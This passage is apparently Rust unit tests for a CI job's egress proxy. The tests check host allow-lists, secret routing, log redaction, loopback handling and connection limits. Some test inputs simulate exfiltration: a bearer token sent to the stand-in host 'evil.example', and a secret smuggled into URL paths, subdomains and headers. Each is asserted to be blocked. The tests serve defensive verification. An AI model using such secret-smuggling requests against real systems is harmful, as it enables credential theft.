    let world = Fake(sent.clone(), Box::new(|_| (200, Vec::new(), String::new())));
    let log = Log::open(&store, serde_json::json!({"job": "build"})).unwrap();
    let setup = Setup { rules, vault: Arc::new(vault), own: Own::default(), provider: None, world: Box::new(world), log: Some(log), token: "ghs_run".to_string(), straight: false, public_only: false, allow_write: None };
    let bed = Bed { door: Door::open("test", 60, setup).unwrap(), sent, job };
    let pass = bed.step();
    let bearer = format!("Authorization: Bearer {}\r\n", *bed.job["NPM_TOKEN"]);
    bed.ask(&pass, "registry.npmjs.org", &get("registry.npmjs.org", "/x?token=query", &bearer));
    bed.ask(&pass, "evil.example", &get("evil.example", "/", &bearer));
    let folder = crate::door_log::folder(&store);
    let text = std::fs::read_dir(folder).unwrap().flatten().map(|entry| std::fs::read_to_string(entry.path()).unwrap()).collect::<String>();
    let lines: Vec<serde_json::Value> = text.lines().map(|line| serde_json::from_str(line).unwrap()).collect();
    assert_eq!(lines.iter().map(|line| format!("{} {} {} {}", line["verdict"], line["host"], line["secrets"], line["path"])).collect::<Vec<_>>(), [
        r#""sent" "registry.npmjs.org" ["NPM_TOKEN"] "/x""#, r#""stopped" "evil.example" ["NPM_TOKEN"] """#,
    ]);
    assert!(!text.contains(TOKEN) && !text.contains(&*bed.job["NPM_TOKEN"]) && !text.contains("query"));
}

#[cfg(unix)]
#[test]
fn a_job_in_a_container_reaches_a_service_by_its_name() {
    use std::os::unix::net::UnixListener;
    let folder = Scratch::new(std::env::temp_dir().join(format!("azci-door-service-{}", std::process::id())));
    std::fs::create_dir_all(&*folder).unwrap();
    let listener = UnixListener::bind(folder.join("6379")).unwrap();
    let served = thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let mut heard = [0u8; 4];
        stream.read_exact(&mut heard).unwrap();
        stream.write_all(b"+PONG").unwrap();
        heard
    });
    let bed = bed(r#"{"version": 1}"#, &[]);
    bed.door.serves(BTreeMap::from([("redis".to_string(), folder.to_path_buf())]));
    let pass = bed.step();
    let (mut stream, status) = bed.greet(&pass.word, "redis:6379");
    assert_eq!(status, 200);
    stream.write_all(b"PING").unwrap();
    let mut answer = String::new();
    stream.read_to_string(&mut answer).unwrap();
    assert_eq!((served.join().unwrap(), answer.as_str()), (*b"PING", "+PONG"));
    assert_eq!((bed.greet(&pass.word, "redis:1").1, bed.greet(&pass.word, "postgres:5432").1), (502, 403));
}

/// What a program without TLS gets that asks the door on the loopback in `folder`.
#[cfg(unix)]
fn ask_on_the_loopback(folder: &std::path::Path, text: &str) -> Option<String> {
    let mut stream = std::os::unix::net::UnixStream::connect(folder.join(LOOPBACK_PORT.to_string())).ok()?;
    // a listener whose step has ended closes the connection at once
    stream.set_read_timeout(Some(Duration::from_secs(20))).ok()?;
    stream.write_all(text.as_bytes()).ok()?;
    let mut answer = String::new();
    let _ = stream.read_to_string(&mut answer);
    Some(answer)
}

#[cfg(unix)]
#[test]
fn a_program_without_tls_asks_on_the_loopback_and_the_rules_are_the_same() {
    let folder = Scratch::new(std::env::temp_dir().join(format!("azci-door-loopback-{}", std::process::id())));
    std::fs::create_dir_all(&*folder).unwrap();
    let bed = bed(r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["index.crates.io", "*.wide.example"]}}}, "secrets": {"may_go_to": {"KEY": ["registry.npmjs.org"]}}}"#, &[("KEY", KEY)]);
    let mut pass = bed.step();
    assert!(ask_on_the_loopback(&folder, "").is_none(), "there is no port before it is opened");
    // what a step left there that was killed is no hindrance
    drop(std::os::unix::net::UnixListener::bind(folder.join(LOOPBACK_PORT.to_string())).unwrap());
    bed.door.on_the_loopback(&folder, &mut pass).unwrap();
    // the engine takes this lock before it gives the port to a program that listens there
    let port = || crate::fsio::lock_file(&folder.join("1~")).unwrap();
    assert!(port().is_none(), "a program of the job could stand in the place of the door");
    let request = |method: &str, target: &str, host: &str, more: &str| format!("{method} {target} HTTP/1.1\r\nHost: {host}\r\n{more}\r\n");
    let asked = |text: &str| ask_on_the_loopback(&folder, text).unwrap();

    // two requests over one connection, and the host sees the path only
    let one = request("GET", "https://index.crates.io/config.json", "index.crates.io", "");
    let two = request("GET", "https://Index.crates.io:443/it/oa/itoa?x=1", "index.crates.io", "Connection: close\r\n");
    let said = asked(&format!("{one}{two}"));
    assert_eq!(said.matches("HTTP/1.1 200").count(), 2, "{said}");
    let sent: Vec<(String, String)> = bed.sent.lock().unwrap().iter().map(|(host, _, target, _, _)| (host.clone(), target.clone())).collect();
    assert_eq!(sent, [("index.crates.io".to_string(), "/config.json".to_string()), ("index.crates.io".to_string(), "/it/oa/itoa?x=1".to_string())]);

    // everything else is refused, whatever the request calls itself
    for (text, status) in [
        (request("GET", "https://static.crates.io/x", "static.crates.io", ""), 403),
        (request("GET", "https://index.crates.io/x", "static.crates.io", ""), 400),
        (request("GET", "http://index.crates.io/x", "index.crates.io", ""), 400),
        (request("GET", "/x", "index.crates.io", ""), 400),
        (request("GET", "https://127.0.0.1/x", "127.0.0.1", ""), 400),
        (request("GET", "https://me@index.crates.io/x", "index.crates.io", ""), 400),
        (request("CONNECT", "index.crates.io:443", "index.crates.io", ""), 501),
        (request("GET", &format!("https://index.crates.io/{KEY}"), "index.crates.io", ""), 403),
        (request("GET", &format!("https://{KEY}.wide.example/"), "wide.example", ""), 403),
        (request("GET", &format!("https://{KEY}.wide.example/://x"), &format!("{KEY}.wide.example"), ""), 403),
        (format!("GET https://{KEY}.wide.example/x://y HTTP/1.1\r\n\r\n"), 403),
        (request("GET", "https://index.crates.io/x", "index.crates.io", &format!("X-Key: {KEY}\r\n")), 403),
    ] {
        let said = asked(&text);
        assert!(said.starts_with(&format!("HTTP/1.1 {status} ")), "{text} {said}");
    }
    assert_eq!(bed.sent(), 2, "nothing of it left");
    let said = bed.door.end(&pass);
    assert!(said.asked && said.refused.iter().any(|line| line.starts_with("static.crates.io")) && !said.stopped.is_empty(), "{said:?}");
    assert!(!format!("{said:?}").to_ascii_lowercase().contains(&KEY.to_ascii_lowercase()), "the report does not say the secret: {said:?}");
    assert!(ask_on_the_loopback(&folder, &two).is_none_or(|said| said.is_empty()), "the step has ended");
    drop(pass);
    assert!(!folder.join("1").exists() && port().is_some(), "the port goes with the pass");
}

#[test]
fn the_addresses_of_a_host_are_tried_in_turns_and_the_one_that_answered_first() {
    let at = |text: &str| text.parse::<SocketAddr>().unwrap();
    let (a, b, c, six, seven) = (at("192.0.2.1:80"), at("192.0.2.2:80"), at("192.0.2.3:80"), at("[2001:db8::1]:80"), at("[2001:db8::2]:80"));
    assert_eq!(in_turns(vec![six, seven, a, b, c], None), [a, six, b, seven, c]);
    assert_eq!(in_turns(vec![six, seven, a], Some(seven)), [seven, a, six]);
    // an address that the host no longer has is not asked
    assert_eq!(in_turns(vec![a], Some(b)), [a]);
    assert!(in_turns(Vec::new(), Some(a)).is_empty());
}

/// A job opens more connections than the door takes. Before, the one too many was closed without a word, and its program said "the connection was reset".
#[test]
fn a_guest_that_is_turned_away_is_told_so_and_the_report_says_it() {
    let bed = bed(r#"{"version": 1}"#, &[]);
    let pass = bed.step();
    bed.door.shared.open.fetch_add(MOST_CONNECTIONS, Ordering::AcqRel);
    assert_eq!(bed.greet(&pass.word, "example.com:443").1, 503);
    bed.door.shared.open.fetch_sub(MOST_CONNECTIONS, Ordering::AcqRel);
    assert_eq!(bed.greet(&pass.word, "example.com:443").1, 200, "the next one is taken");
    let said = bed.door.end(&pass);
    assert!(said.notes.iter().any(|line| line.starts_with("1 connections were not taken")), "{said:?}");
    let next = bed.step();
    assert!(bed.door.end(&next).notes.is_empty(), "it is said once");
}

/// The computer has no thread for a moment, or for longer.
#[test]
fn a_connection_waits_for_a_thread_and_comes_back_when_none_starts() {
    let tries = AtomicUsize::new(0);
    let (say, heard) = std::sync::mpsc::channel();
    let third = |work: Work| match tries.fetch_add(1, Ordering::AcqRel) {
        0 | 1 => Err(io::Error::from(io::ErrorKind::WouldBlock)),
        _ => guest_thread(work),
    };
    assert_eq!(on_its_own("a stream", move |stream| say.send(stream).unwrap(), Duration::from_secs(60), third), Ok(()));
    assert_eq!(heard.recv_timeout(Duration::from_secs(20)), Ok("a stream"));
    assert_eq!(tries.load(Ordering::Acquire), 3);
    let never = |_: Work| Err(io::Error::from(io::ErrorKind::WouldBlock));
    assert_eq!(on_its_own("a stream", |_| panic!("nobody serves it"), Duration::from_millis(120), never), Err("a stream"));
}

/// The thread is there, and the computer lets it run only later. The connection is still its own then.
#[test]
fn a_thread_that_begins_late_still_has_its_connection() {
    let later = Mutex::new(Vec::new());
    let (say, heard) = std::sync::mpsc::channel();
    let keeps = |work: Work| {
        later.lock().unwrap().push(work);
        Ok(())
    };
    assert_eq!(on_its_own("a stream", move |stream| say.send(stream).unwrap(), Duration::from_secs(60), keeps), Ok(()));
    for work in later.into_inner().unwrap() {
        work();
    }
    assert_eq!(heard.try_recv(), Ok("a stream"));
}
